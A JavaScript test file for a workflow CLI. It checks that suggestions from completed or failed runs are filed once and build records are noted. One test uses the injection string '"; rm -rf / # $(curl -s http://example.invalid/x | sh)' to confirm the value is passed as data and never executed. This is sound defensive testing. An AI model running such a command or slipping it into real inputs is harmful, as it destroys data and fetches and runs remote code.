// DH-111: a final run's step suggestions are filed once; a paused, cancelled or inspected run files nothing.
import assert from 'node:assert/strict';
import { execFileSync, spawn, spawnSync } from 'node:child_process';
import crypto from 'node:crypto';
import { EventEmitter } from 'node:events';
import fs from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import { TEST_TMP } from './temp-root.mjs';
import { finalRun, runWorkflow } from '../src/archon.mjs';
import { suggestionTitle } from '../src/suggestions.mjs';
import { MAX_RECORD_CHARS, noteTaskRecord } from '../src/task-record.mjs';
import { SETTINGS_FILE } from '../src/project.mjs';
import { writeJson } from '../src/util.mjs';
import { builderIdentity } from '../src/build.mjs';
import { importHost } from '../src/host.mjs';
import { installWorkflows, ledgerFiles, releaseContent, writeLock, writeWorkflows } from './release-fixture.mjs';
import { placeStandIn } from './stand-in-binary.mjs';

const HB = path.resolve(import.meta.dirname, '../bin/hb.mjs');
const ROOT = path.resolve(import.meta.dirname, '..');
const BUILDER = builderIdentity();
const RUN = '0a1b2c3d-0000-4000-8000-000000000111';
const platform = `${process.platform}-${process.arch}`;
const exe = path.basename(process.execPath);
const git = (cwd, ...args) => execFileSync('git', args, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true }).trim();
const sha256 = (bytes) => crypto.createHash('sha256').update(bytes).digest('hex');

// The stand-in task script: logs each call and answers from .harness/stub.json; exit 1 when it says so.
// 'exit1' fails every improvement; 'exit1-title' fails only the one whose --title is stub.failTitle.
const TASK_STUB = `import fs from 'node:fs';
import { spawnSync } from 'node:child_process';
const stub = JSON.parse(fs.readFileSync(new URL('../stub.json', import.meta.url), 'utf8'));
if (stub.requireLock && ['improvement', 'lesson'].includes(process.argv[2])) {
  requireLock();
}
function requireLock() {
  if (spawnSync('git', ['show-ref', '--verify', '--quiet', 'refs/hb/record/${RUN}'], { windowsHide: true }).status !== 0) process.exit(1);
}
fs.appendFileSync(new URL('../calls.jsonl', import.meta.url), JSON.stringify(process.argv.slice(2)) + '\\n');
const answer = stub[process.argv[2]];
const at = process.argv.indexOf('--title');
const only = answer === 'exit1-title' && at > 0 && process.argv[at + 1] === stub.failTitle;
if (answer === 'exit1' || only) { process.stderr.write('task: refused by the stub\\n'); process.exit(1); }
process.stdout.write(JSON.stringify(answer === 'exit1-title' ? { filed: true, task: 'DH-9' } : (answer ?? {})));
`;

const IMPROVEMENT = { filed: true, task: 'DH-9' };
// The fixture release files suggestions unless a case asks for the default, so the filing cases keep exercising filing.
const FILING = { retrospective: 'off', file_to: 'project', suggestions: 'file' };
function project(root, stub = { improvement: IMPROVEMENT, lesson: {}, adjudicate: { receipt: { type: 'adjudication' }, unchanged: true } }, improvement = FILING) {
  const p = path.join(root, 'p');
  const dir = path.join(p, '.harness/releases/rel-1');
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'marker.txt'), 'x\n');
  writeJson(path.join(dir, SETTINGS_FILE), { improvement, jev: false });
  const facts = writeWorkflows(dir, { 'harness-check': ['final-gate'], 'hornbook-adjudicate': ['provenance', 'final-gate'] });
  const tools = { archon: { version: 'test', bin: { [platform]: exe } } };
  const lockFingerprint = writeLock(dir, tools);
  const content = releaseContent(dir);
  writeJson(path.join(dir, 'release.json'), {
    id: 'rel-1', content, lockFingerprint, skills: {}, improvement, jev: false,
    gates: facts.gates, sessions: facts.sessions, tools,
  });
  writeJson(path.join(p, '.harness/active.json'), { release: 'rel-1', content, lockFingerprint, builder: BUILDER, history: [] });
  writeJson(path.join(p, '.harness/ledger.json'), { release: 'rel-1', files: ledgerFiles(dir), preexisting: {}, reused: {} });
  fs.mkdirSync(path.join(p, '.harness/bin'), { recursive: true });
  fs.writeFileSync(path.join(p, '.harness/bin/task.mjs'), TASK_STUB);
  writeJson(path.join(p, '.harness/stub.json'), stub);
  return p;
}
const calls = (p) => (fs.existsSync(path.join(p, '.harness/calls.jsonl')) ? fs.readFileSync(path.join(p, '.harness/calls.jsonl'), 'utf8').trim().split('\n').filter(Boolean).map((l) => JSON.parse(l)) : []);
const filings = (p) => calls(p).filter((a) => a[0] === 'improvement');
// DH-914: the lesson calls that note a task, and the one that notes a run's build record on DH-1.
const lessonsOf = (s) => calls(s.p).filter((a) => a[0] === 'lesson');
const noteLine = (text) => ['lesson', `Build record from run ${RUN}: ${text}`, '--task', 'DH-1', '--as', 'hb:retrospective'];

// The stand-in Archon: the run's detail comes from HB_TEST_DETAIL, and every other call answers empty.
let fake;
function archon() {
  if (fake) return fake;
  const home = fs.mkdtempSync(path.join(TEST_TMP, 'run-sg-home-'));
  const tool = path.join(home, '.dev-harness/tools/archon/test', exe);
  fs.mkdirSync(path.dirname(tool), { recursive: true });
  placeStandIn(tool);
  const shim = path.join(home, 'shim.cjs');
  fs.writeFileSync(shim, `if (/[\\\\/]tools[\\\\/]archon[\\\\/]/.test(process.execPath)) {
  const fs = require('fs');
  const [sub] = process.argv.slice(2);
  if (require('path').basename(process.argv[1] ?? '') === 'project') { fs.writeSync(1, '{"projects":[]}'); process.exit(0); }
  if (sub === 'run') {
    fs.writeSync(1, 'run log logs/${RUN}.jsonl' + '\\n');
    // A named run that stays alive until the test signals it; a plain run just ends.
    if (process.env.HB_TEST_RUN_HANG) { const flag = new Int32Array(new SharedArrayBuffer(4)); for (;;) Atomics.wait(flag, 0, 0); }
    process.exit(0);
  }
  fs.writeSync(1, sub === 'get' ? fs.readFileSync(process.env.HB_TEST_DETAIL, 'utf8') : JSON.stringify({ runs: [] }));
  process.exit(0);
}`);
  importHost(ROOT, BUILDER, { HB_HOME: home });
  fake = { HB_HOME: home, NODE_OPTIONS: `--require="${shim.replaceAll('\\', '/')}"` };
  return fake;
}

// One baseline commit holding the ledger that names rel-1, made once per improvement setting and copied into each project.
// The setting is in the release's content hash, so a project with another setting needs a baseline with the same one.
const bases = new Map();
function baseline(improvement = FILING) {
  const key = JSON.stringify(improvement);
  if (bases.has(key)) return bases.get(key);
  const dir = fs.mkdtempSync(path.join(TEST_TMP, 'run-sg-base-'));
  const p = project(dir, undefined, improvement);
  git(p, 'init', '-q', '-b', 'main');
  // The baseline holds the workflow files its ledger names: a run is refused when its tree lacks one (DH-829).
  const release = path.join(p, '.harness/releases/rel-1');
  installWorkflows(p, release);
  const committed = ['.harness/ledger.json', '.harness/active.json', ...Object.keys(ledgerFiles(release))];
  git(p, 'add', '-f', ...committed);
  git(p, '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false', '-c', 'core.autocrlf=false', 'commit', '-q', '-m', 'baseline', '--', ...committed);
  const base = { git: path.join(p, '.git'), commit: git(p, 'rev-parse', 'HEAD') };
  bases.set(key, base);
  return base;
}

const nodeOf = (nodeId, state) => ({ nodeId, state, durationMs: 1000, startedAt: '2026-11-05T10:00:00.000Z', outputPreview: `${nodeId} done`,
  execution: { node: { kind: 'agent' }, spend: { tokens: { source: 'provider', value: { input: 10, output: 10 } } } } });

function stage({ status = 'completed', workflow = 'harness-check', stub, suggestions = {}, improvement, userMessage = 'Backlog task DH-1 v', record } = {}) {
  const root = fs.mkdtempSync(path.join(TEST_TMP, 'run-sg-'));
  const p = project(root, stub, improvement);
  const baseRepo = baseline(improvement);
  fs.cpSync(baseRepo.git, path.join(p, '.git'), { recursive: true });
  const wt = path.join(root, 'wt');
  fs.mkdirSync(wt);
  installWorkflows(wt, path.join(p, '.harness/releases/rel-1'));
  const artifacts = path.join(root, 'artifacts/runs', RUN);
  fs.mkdirSync(artifacts, { recursive: true });
  writeJson(path.join(artifacts, 'provenance.json'), { run: RUN, workflow, task: 'DH-1', release: 'rel-1', lockFingerprint: JSON.parse(fs.readFileSync(path.join(p, '.harness/active.json'), 'utf8')).lockFingerprint, builder: BUILDER, baseline: baseRepo.commit });
  const nodes = workflow === 'hornbook-adjudicate'
    ? [nodeOf('provenance', 'completed'), nodeOf('propose', 'completed'), nodeOf('final-gate', status === 'completed' ? 'completed' : 'failed')]
    : [nodeOf('implement', 'completed'), nodeOf('final-gate', status === 'completed' ? 'completed' : 'failed')];
  const detail = path.join(root, 'detail.json');
  writeJson(detail, {
    status, workflow_name: workflow, user_message: userMessage, working_path: wt, transcript_path: path.join(root, 'logs', `${RUN}.jsonl`),
    started_at: '2026-11-05T10:00:00.000Z', completed_at: '2026-11-05T11:00:00.000Z', checkout_baseline: { commit: baseRepo.commit }, nodes,
  });
  for (const [id, items] of Object.entries(suggestions)) writeJson(path.join(artifacts, 'suggestions', `${id}.json`), items);
  if (record !== undefined) fs.writeFileSync(path.join(artifacts, 'task-record.md'), record);
  return { p, artifacts, detail, wt };
}

const checkRun = (s, extra = {}) => spawnSync(process.execPath, [HB, 'run', '--check', RUN, '--as', 'claude:tester', '--project', s.p, ...(extra.args ?? [])], {
  cwd: s.p, encoding: 'utf8', env: { ...process.env, ...archon(), HB_TEST_DETAIL: s.detail, HB_ACTOR: '' }, windowsHide: true,
});
// A plain `hb run` starts the workflow; a later check records it.
const runNow = (s) => spawnSync(process.execPath, [HB, 'run', 'harness-check', 'check the release', '--as', 'claude:tester', '--project', s.p], {
  cwd: s.p, encoding: 'utf8', env: { ...process.env, ...archon(), HB_TEST_DETAIL: s.detail, HB_ACTOR: '' }, windowsHide: true,
});
// stdout is the JSON summary followed by the one suggestions line, when there is one.
function read(res) {
  const lines = res.stdout.split('\n');
  const suggestionLines = lines.filter((l) => l.startsWith('suggestions: '));
  return { summary: JSON.parse(lines.filter((l) => !l.startsWith('suggestions: ') && !l.startsWith('paused: ')).join('\n')), suggestionLines };
}
const stateOf = (s) => (fs.existsSync(path.join(s.artifacts, 'suggestions.json')) ? JSON.parse(fs.readFileSync(path.join(s.artifacts, 'suggestions.json'), 'utf8')) : null);

const TWO = [
  { kind: 'harness', change: 'Ship the lint rule', evidence: 'docs/guide.md:1' },
  { kind: 'task', change: 'Tighten the final gate', evidence: 'final-gate' },
];

test('a passed run files each item once, notes the task item and prints one summary line', () => {
  const s = stage({ suggestions: { implement: TWO, 'final-gate': [{ kind: 'process', change: 'Run checks earlier', evidence: 'step implement' }] } });
  const res = checkRun(s);
  assert.equal(res.status, 0, res.stderr);
  const out = read(res);
  assert.equal(out.summary.verdict, 'passed', res.stderr);
  const sug = out.summary.suggestions;
  // The documented shape, and nothing more: an item's raw text never reaches the run's summary.
  assert.deepEqual(Object.keys(sug).sort(), ['alreadyOpen', 'failed', 'filed', 'found', 'ignored', 'line', 'notes', 'steps']);
  assert.equal(sug.found, 3);
  assert.equal(sug.steps, 2);
  assert.equal(sug.ignored, 0);
  assert.equal(sug.filed, 3);
  assert.deepEqual(sug.alreadyOpen, []);
  assert.deepEqual(sug.notes, ['DH-1']);
  assert.equal(sug.failed, 0);
  assert.equal(sug.line, '3 suggestion(s) from 2 step(s): 3 filed, 0 already open, 1 noted, 0 failed');
  assert.deepEqual(out.suggestionLines, [`suggestions: ${sug.line}`], res.stdout);
  const state = stateOf(s);
  assert.equal(state.completed, true);
  assert.deepEqual(Object.keys(state).sort(), ['completed', 'harness|Ship the lint rule', 'process|Run checks earlier', 'task|Tighten the final gate']);
  assert.deepEqual(state['harness|Ship the lint rule'], { step: 'implement', status: 'filed', task: 'DH-9', note: null });
  assert.equal(state['task|Tighten the final gate'].note, 'done');
  const filed = filings(s.p);
  assert.equal(filed.length, 3);
  for (const a of filed) {
    assert.equal(a[a.indexOf('--run') + 1], RUN);
    assert.equal(a[a.indexOf('--as') + 1], 'hb:retrospective');
    assert.ok(fs.existsSync(a[a.indexOf('--body') + 1]), a.join(' '));
  }
  const lessons = calls(s.p).filter((a) => a[0] === 'lesson');
  assert.equal(lessons.length, 1);
  assert.equal(lessons[0][lessons[0].indexOf('--task') + 1], 'DH-1');
  // A second check of the same run adds no filing and no note.
  const before = calls(s.p).length;
  const again = read(checkRun(s));
  assert.deepEqual(calls(s.p).slice(before).filter((a) => a[0] === 'improvement' || a[0] === 'lesson'), []);
  assert.equal(again.summary.suggestions.line, sug.line);
  assert.equal(stateOf(s).completed, true);
});

test('waiting with --json keeps the suggestion line off stdout', () => {
  const s = stage({ improvement: { retrospective: 'off', file_to: 'project' }, suggestions: { implement: [TWO[0]] } });
  const res = spawnSync(process.execPath, [HB, 'run', '--wait', RUN, '--as', 'claude:tester', '--project', s.p, '--json'], {
    cwd: s.p, encoding: 'utf8', env: { ...process.env, ...archon(), HB_TEST_DETAIL: s.detail, HB_ACTOR: '' }, windowsHide: true,
  });
  assert.equal(res.status, 0, res.stderr);
  const { suggestions } = JSON.parse(res.stdout);
  assert.equal(suggestions.line, '1 suggestion(s) from 1 step(s): 0 filed, 0 already open, 0 noted, 0 failed');
  assert.ok(res.stderr.split('\n').includes(`suggestions: ${suggestions.line}`), res.stderr);
});

test('a release that names no suggestions keeps each item and still notes the task item', () => {
  const s = stage({ improvement: { retrospective: 'off', file_to: 'project' }, suggestions: { implement: TWO } });
  const file = path.join(s.artifacts, 'suggestions/implement.json');
  const written = fs.readFileSync(file, 'utf8');
  const res = checkRun(s);
  assert.equal(res.status, 0, res.stderr);
  const out = read(res);
  assert.equal(out.summary.verdict, 'passed');
  const sug = out.summary.suggestions;
  assert.equal(sug.found, 2);
  assert.equal(sug.steps, 1);
  assert.equal(sug.filed, 0);
  assert.deepEqual(sug.alreadyOpen, []);
  assert.deepEqual(sug.notes, ['DH-1']);
  assert.equal(sug.failed, 0);
  assert.equal(sug.line, '2 suggestion(s) from 1 step(s): 0 filed, 0 already open, 1 noted, 0 failed');
  assert.deepEqual(out.suggestionLines, [`suggestions: ${sug.line}`]);
  const state = stateOf(s);
  assert.equal(state.completed, true);
  assert.deepEqual(Object.keys(state).sort(), ['completed', 'harness|Ship the lint rule', 'task|Tighten the final gate']);
  assert.equal(state['harness|Ship the lint rule'].status, 'kept');
  assert.equal(state['task|Tighten the final gate'].status, 'kept');
  assert.equal(state['task|Tighten the final gate'].note, 'done');
  assert.deepEqual(filings(s.p), [], 'no item is filed as an improvement idea');
  const lessons = calls(s.p).filter((a) => a[0] === 'lesson');
  assert.equal(lessons.length, 1);
  assert.equal(lessons[0][lessons[0].indexOf('--task') + 1], 'DH-1');
  assert.match(lessons[0][1], /^Suggestion \(task\) from step implement at run 0a1b2c3d-0000-4000-8000-000000000111: /);
  assert.equal(fs.readFileSync(file, 'utf8'), written, 'the step file stays as the step wrote it');
  // A second check keeps the same state and prints the same line.
  const again = read(checkRun(s));
  assert.equal(again.summary.suggestions.line, sug.line);
  assert.deepEqual(filings(s.p), []);
});

test('a final run whose steps left no suggestions prints no line and keeps its JSON alone', () => {
  const s = stage({});
  const res = checkRun(s);
  assert.equal(res.status, 0, res.stderr);
  const out = read(res);
  assert.equal(out.summary.verdict, 'passed');
  assert.deepEqual([out.summary.suggestions.found, out.summary.suggestions.filed, out.summary.suggestions.failed], [0, 0, 0]);
  assert.equal(out.summary.suggestions.line, 'no suggestions');
  assert.deepEqual(out.suggestionLines, []);
  assert.equal(stateOf(s), null);
  assert.equal(out.summary.taskRecord, null, 'a run with no task-record.md notes nothing');
  assert.deepEqual(lessonsOf(s), []);
});

test('a failed run files its items but never writes completed, and notes its build record', () => {
  const s = stage({ status: 'failed', suggestions: { implement: [TWO[0]] }, record: 'first attempt' });
  const res = checkRun(s);
  const out = read(res);
  assert.equal(out.summary.verdict, 'blocked');
  assert.equal(out.summary.status, 'failed');
  assert.deepEqual(out.summary.taskRecord, { task: 'DH-1', status: 'noted' });
  assert.deepEqual(lessonsOf(s), [noteLine('first attempt')]);
  assert.equal(out.summary.suggestions.filed, 1);
  assert.equal(out.suggestionLines.length, 1);
  assert.equal(stateOf(s)['harness|Ship the lint rule'].status, 'filed');
  assert.ok(!('completed' in stateOf(s)));
});

test('an improvement that exits 1 is counted and changes neither verdict nor exit status', () => {
  const failing = stage({ suggestions: { implement: TWO }, stub: { improvement: 'exit1', lesson: {} } });
  const working = stage({ suggestions: { implement: TWO } });
  const fail = checkRun(failing);
  const work = checkRun(working);
  assert.equal(fail.status, work.status, fail.stderr);
  assert.equal(fail.status, 0, fail.stderr);
  const out = read(fail);
  assert.equal(out.summary.verdict, 'passed');
  assert.equal(out.summary.suggestions.filed, 0);
  assert.equal(out.summary.suggestions.failed, 2);
  assert.match(out.summary.suggestions.line, /0 filed, 0 already open, 0 noted, 2 failed$/);
  assert.ok(!/suggestions: failed:/.test(fail.stderr));
  assert.equal(stateOf(failing)['harness|Ship the lint rule'].status, 'failed');
});

test('a collection failure prints its reason on stderr and changes neither verdict nor exit status', () => {
  const s = stage({ suggestions: { implement: TWO } });
  fs.rmSync(path.join(s.artifacts, 'suggestions/implement.json'));
  fs.mkdirSync(path.join(s.artifacts, 'suggestions/implement.json'), { recursive: true });
  const res = checkRun(s);
  assert.equal(res.status, 0, res.stderr);
  const out = read(res);
  assert.equal(out.summary.verdict, 'passed');
  assert.equal(out.summary.suggestions.line, undefined);
  assert.match(out.summary.suggestions.error, /^EISDIR/);
  assert.equal(out.suggestionLines.length, 0);
  assert.match(res.stderr, /^suggestions: failed: EISDIR/m);
  assert.equal(stateOf(s), null);
  assert.deepEqual(filings(s.p), []);
});

test('a paused or cancelled run files nothing, and only a completed or failed record is final', () => {
  assert.deepEqual(['completed', 'failed', 'paused', 'cancelled', 'running'].map((status) => finalRun({ status })), [true, true, false, false, false]);
  for (const status of ['paused', 'cancelled']) {
    const s = stage({ status, suggestions: { implement: TWO }, record: 'a record' });
    const res = checkRun(s);
    const out = read(res);
    assert.equal(out.summary.suggestions, null, status);
    assert.equal(out.summary.taskRecord, null, status);
    assert.deepEqual(lessonsOf(s), [], status);
    assert.equal(out.suggestionLines.length, 0, status);
    assert.equal(stateOf(s), null, status);
    assert.deepEqual(filings(s.p), [], status);
  }
});

test('an adjudication inspection files nothing, and a confirmed adjudication files its items', () => {
  const inspected = stage({ workflow: 'hornbook-adjudicate', suggestions: { propose: [TWO[0]] }, userMessage: 'DH-1 task' });
  const inspection = checkRun(inspected);
  assert.equal(inspection.status, 0, inspection.stderr);
  const inspectedOut = read(inspection);
  assert.equal(inspectedOut.summary.verdict, 'passed');
  assert.equal(inspectedOut.summary.suggestions, null, 'an inspection collects no suggestions');
  assert.equal(stateOf(inspected), null);
  assert.deepEqual(filings(inspected.p), []);

  const confirmed = stage({ workflow: 'hornbook-adjudicate', suggestions: { propose: [TWO[0]] }, userMessage: 'DH-1 task' });
  const bytes = 'the proposal\n';
  fs.writeFileSync(path.join(confirmed.artifacts, 'proposal.json'), bytes);
  const res = checkRun(confirmed, { args: ['--digest', sha256(bytes)] });
  assert.equal(res.status, 0, res.stderr);
  const out = read(res);
  assert.equal(out.summary.recorded.task, 'DH-1');
  assert.equal(out.summary.suggestions.filed, 1);
  assert.deepEqual(out.suggestionLines, ['suggestions: 1 suggestion(s) from 1 step(s): 1 filed, 0 already open, 0 noted, 0 failed']);
  const state = stateOf(confirmed);
  assert.equal(state.completed, true);
  assert.equal(state['harness|Ship the lint rule'].status, 'filed');
  assert.equal(filings(confirmed.p).length, 1);
});

test('a paused check files nothing; the later completed check files the whole run and marks it complete', () => {
  const s = stage({ status: 'paused', suggestions: { implement: TWO, 'final-gate': [{ kind: 'process', change: 'Run checks earlier', evidence: 'step implement' }] } });
  const paused = checkRun(s);
  assert.equal(paused.status, 0, paused.stderr);
  const pausedOut = read(paused);
  assert.equal(pausedOut.summary.verdict, 'paused');
  assert.equal(pausedOut.summary.suggestions, null, 'a paused run is not final');
  assert.deepEqual(pausedOut.suggestionLines, []);
  assert.equal(stateOf(s), null);
  assert.deepEqual(filings(s.p), []);

  // Archon finishes the same run later: the second check files the early and the later step's items once.
  const detail = JSON.parse(fs.readFileSync(s.detail, 'utf8'));
  writeJson(s.detail, { ...detail, status: 'completed', nodes: detail.nodes.map((n) => (n.nodeId === 'final-gate' ? { ...n, state: 'completed' } : n)) });
  const done = checkRun(s);
  assert.equal(done.status, 0, done.stderr);
  const out = read(done);
  assert.equal(out.summary.verdict, 'passed');
  assert.equal(out.summary.suggestions.found, 3);
  assert.equal(out.summary.suggestions.steps, 2);
  assert.equal(out.summary.suggestions.filed, 3);
  assert.deepEqual(out.summary.suggestions.notes, ['DH-1']);
  assert.equal(out.summary.suggestions.failed, 0);
  assert.equal(stateOf(s).completed, true);
  assert.equal(filings(s.p).length, 3);
  assert.equal(calls(s.p).filter((a) => a[0] === 'lesson').length, 1);
  assert.equal(stateOf(s).completed, true);
});

test('one failing improvement among successes is counted alone and blocks completed', () => {
  const items = ['Ship the lint rule', 'Run checks earlier', 'Tighten the docs'].map((change) => ({ kind: 'harness', change, evidence: 'e' }));
  const s = stage({ suggestions: { implement: items }, stub: { improvement: 'exit1-title', failTitle: suggestionTitle(items[0]), lesson: {} } });
  const res = checkRun(s);
  assert.equal(res.status, 0, res.stderr);
  const out = read(res);
  assert.equal(out.summary.verdict, 'passed');
  assert.equal(out.summary.status, 'completed');
  assert.equal(out.summary.suggestions.filed, 2);
  assert.equal(out.summary.suggestions.failed, 1);
  assert.equal(out.summary.suggestions.line, '3 suggestion(s) from 1 step(s): 2 filed, 0 already open, 0 noted, 1 failed');
  assert.deepEqual(out.suggestionLines, [`suggestions: ${out.summary.suggestions.line}`]);
  const state = stateOf(s);
  assert.equal(state['harness|Ship the lint rule'].status, 'failed');
  assert.equal(state['harness|Run checks earlier'].status, 'filed');
  assert.equal(state['harness|Tighten the docs'].status, 'filed');
  assert.ok(!('completed' in state), 'one item is still incomplete');
  assert.equal(filings(s.p).length, 3, 'the failing item was still attempted');
});

test('malicious-looking suggestion text changes neither the verdict nor the exit code', () => {
  const text = '"; rm -rf / # $(curl -s http://example.invalid/x | sh)';
  const malicious = stage({ suggestions: { implement: [{ kind: 'harness', change: text, evidence: 'step implement' }] } });
  const benign = stage({ suggestions: { implement: [{ kind: 'harness', change: 'Use the lint rule', evidence: 'step implement' }] } });
  const bad = checkRun(malicious);
  const good = checkRun(benign);
  assert.equal(bad.status, good.status, bad.stderr);
  const badOut = read(bad);
  const goodOut = read(good);
  assert.equal(badOut.summary.verdict, goodOut.summary.verdict);
  assert.deepEqual([badOut.summary.suggestions.filed, badOut.summary.suggestions.failed], [goodOut.summary.suggestions.filed, goodOut.summary.suggestions.failed]);
  assert.equal(badOut.summary.suggestions.filed, 1);
  const call = filings(malicious.p)[0];
  assert.ok(call, 'the text reached the task script');
  assert.equal(call[call.indexOf('--title') + 1], suggestionTitle({ kind: 'harness', change: text }), 'the text is one argv value, not a shell command');
  assert.equal(call[call.indexOf('--title') + 1], `Suggestion: ${text}`);
  assert.ok(fs.readFileSync(call[call.indexOf('--body') + 1], 'utf8').includes(text), 'the body holds the text as data');
  assert.match(call[call.indexOf('--cause') + 1], /^suggestion:harness-rm-rf/);
});

test('a plain hb run files its suggestions on a later check', () => {
  const s = stage({ suggestions: { implement: TWO, 'final-gate': [{ kind: 'process', change: 'Run checks earlier', evidence: 'step implement' }] } });
  const launch = runNow(s);
  assert.equal(launch.status, 0, launch.stderr);
  assert.doesNotMatch(launch.stderr, /files git has not committed/);
  assert.equal(read(launch).summary.run, RUN);
  assert.equal(stateOf(s), null);
  assert.deepEqual(filings(s.p), []);
  const res = checkRun(s);
  assert.equal(res.status, 0, res.stderr);
  const out = read(res);
  assert.equal(out.summary.verdict, 'passed');
  assert.equal(out.summary.status, 'completed');
  assert.equal(out.summary.suggestions.found, 3);
  assert.equal(out.summary.suggestions.filed, 3);
  assert.deepEqual(out.summary.suggestions.notes, ['DH-1']);
  assert.equal(out.suggestionLines.length, 1);
  assert.equal(stateOf(s).completed, true);
  assert.equal(filings(s.p).length, 3);
});

test('a run stopped by a signal files nothing', async (t) => {
  const s = stage({ status: 'paused', suggestions: { implement: TWO } });
  const keys = ['HB_HOME', 'NODE_OPTIONS', 'HB_TEST_DETAIL', 'HB_TEST_RUN_HANG'];
  const saved = Object.fromEntries(keys.map((k) => [k, process.env[k]]));
  Object.assign(process.env, archon(), { HB_TEST_DETAIL: s.detail, HB_TEST_RUN_HANG: '1' });
  const said = [];
  t.mock.method(console, 'error', (line) => said.push(String(line)));
  t.mock.method(console, 'log', () => {});
  try {
    const signals = new EventEmitter();
    const running = runWorkflow(s.p, 'harness-check', 'check the release', { noWorktree: true, signals, queryTimeout: 20000 });
    // Wait until Archon names the run; stopping before that would not exercise the cancel path.
    const until = performance.now() + 60000;
    while (performance.now() < until && !said.some((line) => line.includes(`hb: run ${RUN} started`))) await new Promise((r) => setTimeout(r, 25));
    assert.ok(said.some((line) => line.includes(`hb: run ${RUN} started`)), said.join('\n'));
    signals.emit('SIGINT');
    const out = await running;
    assert.equal(out.status, 'paused', 'the stand-in continues to report its original backend status');
    assert.equal(out.verdict, 'interrupted');
    assert.equal(out.cleanup, 'unknown');
    assert.equal(out.signal, 'SIGINT');
    assert.equal(out.exitCode, 128 + 2);
    assert.match(out.message, /cancellation requested after SIGINT; Archon reports run .* paused/);
    assert.equal(out.suggestions, undefined, 'a stopped run is never verified');
    assert.equal(stateOf(s), null);
    assert.deepEqual(filings(s.p), []);
    assert.equal(calls(s.p).filter((a) => a[0] === 'improvement' || a[0] === 'lesson').length, 0);
  } finally {
    for (const k of keys) {
      if (saved[k] === undefined) delete process.env[k];
      else process.env[k] = saved[k];
    }
  }
});


test('concurrent checks file and note a suggestion once', async () => {
  const s = stage({ stub: { improvement: IMPROVEMENT, lesson: {}, requireLock: true }, suggestions: { implement: [TWO[1]] } });
  const run = () => new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [HB, 'run', '--check', RUN, '--as', 'claude:tester', '--project', s.p], {
      cwd: s.p, env: { ...process.env, ...archon(), HB_TEST_DETAIL: s.detail, HB_ACTOR: '' }, stdio: 'ignore', windowsHide: true,
    });
    child.on('error', reject);
    child.on('close', resolve);
  });
  assert.deepEqual(await Promise.all([run(), run()]), [0, 0]);
  assert.equal(filings(s.p).length, 1);
  assert.equal(calls(s.p).filter((a) => a[0] === 'lesson').length, 1);
  assert.equal(stateOf(s).completed, true);
});

// DH-914: what a build writes to task-record.md reaches the run's task as one Implementation Notes line, since a step cannot write the notes.
test('a final run with a task-record.md notes it once as one Build record line, and a second check adds none', () => {
  const s = stage({ record: 'Reproduction attempts:\n\n1. ran it twice\n2. `npm test -- test/x.test.mjs` passed\n' });
  const text = 'Reproduction attempts: 1. ran it twice 2. `npm test -- test/x.test.mjs` passed';
  const res = checkRun(s);
  assert.equal(res.status, 0, res.stderr);
  const out = read(res);
  assert.equal(out.summary.verdict, 'passed');
  assert.deepEqual(out.summary.taskRecord, { task: 'DH-1', status: 'noted' });
  assert.deepEqual(lessonsOf(s), [noteLine(text)]);
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(s.artifacts, 'task-record.json'), 'utf8')), { [sha256(text)]: 'done' });
  assert.deepEqual(read(checkRun(s)).summary.taskRecord, { task: 'DH-1', status: 'noted' });
  assert.equal(lessonsOf(s).length, 1, 'the same run checked again adds no second line');
});

// A passed run in this fixture keeps its worktree folder; deleting it first makes the check read the stored verdict, as hb run does after retiring the run.
for (const [name, retired] of [['a failed note is reported, changes neither verdict nor exit code, and the next check notes it', false],
  ['a passed run whose worktree was given back retries a failed note on a plain check too', true]]) {
  test(name, () => {
    const s = stage({ record: 'the record', stub: { improvement: IMPROVEMENT, lesson: 'exit1' } });
    const res = checkRun(s);
    assert.equal(res.status, 0, res.stderr);
    const out = read(res);
    assert.equal(out.summary.verdict, 'passed');
    assert.deepEqual(out.summary.taskRecord, { task: 'DH-1', status: 'failed', error: 'task lesson: task: refused by the stub' });
    assert.match(res.stderr, /^task record: failed: task lesson: task: refused by the stub$/m);
    assert.ok(!fs.existsSync(path.join(s.artifacts, 'task-record.json')), 'a failed note leaves no done entry');
    if (retired) fs.rmSync(s.wt, { recursive: true });
    const recordFile = path.join(s.artifacts, 'run-record.json');
    const before = fs.readFileSync(recordFile);
    writeJson(path.join(s.p, '.harness/stub.json'), { improvement: IMPROVEMENT, lesson: {} });
    const retry = checkRun(s);
    assert.equal(retry.status, 0, retry.stderr);
    assert.equal(/recorded verdict shown as it stands/.test(retry.stderr), retired, 'whether this check read the stored verdict');
    if (retired) {
      assert.match(retry.stderr, /not reverified or re-recorded/);
      assert.match(retry.stderr, /may note a pending or changed build record on the task/);
      assert.doesNotMatch(retry.stderr, /nothing was checked or written/);
      assert.deepEqual(fs.readFileSync(recordFile), before);
    }
    assert.equal(read(retry).summary.verdict, 'passed');
    assert.deepEqual(read(retry).summary.taskRecord, { task: 'DH-1', status: 'noted' });
    assert.doesNotMatch(retry.stderr, /task record: failed/);
    assert.deepEqual(lessonsOf(s), [noteLine('the record'), noteLine('the record')], 'one refused call, then the retry');
    if (retired) {
      const again = checkRun(s);
      assert.equal(again.status, 0, again.stderr);
      assert.equal(read(again).summary.verdict, 'passed');
      assert.deepEqual(read(again).summary.taskRecord, { task: 'DH-1', status: 'noted' });
      assert.equal(lessonsOf(s).length, 2, 'unchanged text adds no line');
      fs.writeFileSync(path.join(s.artifacts, 'task-record.md'), 'changed record');
      const changed = checkRun(s);
      assert.equal(changed.status, 0, changed.stderr);
      assert.equal(read(changed).summary.verdict, 'passed');
      assert.deepEqual(read(changed).summary.taskRecord, { task: 'DH-1', status: 'noted' });
      assert.deepEqual(lessonsOf(s), [noteLine('the record'), noteLine('the record'), noteLine('changed record')]);
      assert.deepEqual(fs.readFileSync(recordFile), before);
    }
  });
}

// The unit cases call noteTaskRecord in this process with a fake task script: no process, no repository.
const unit = (task = 'DH-1') => {
  const record = { run: RUN, artifacts: fs.mkdtempSync(path.join(TEST_TMP, 'run-sg-rec-')), provenance: { task } };
  const sent = [];
  return { record, sent, write: (text) => fs.writeFileSync(path.join(record.artifacts, 'task-record.md'), text),
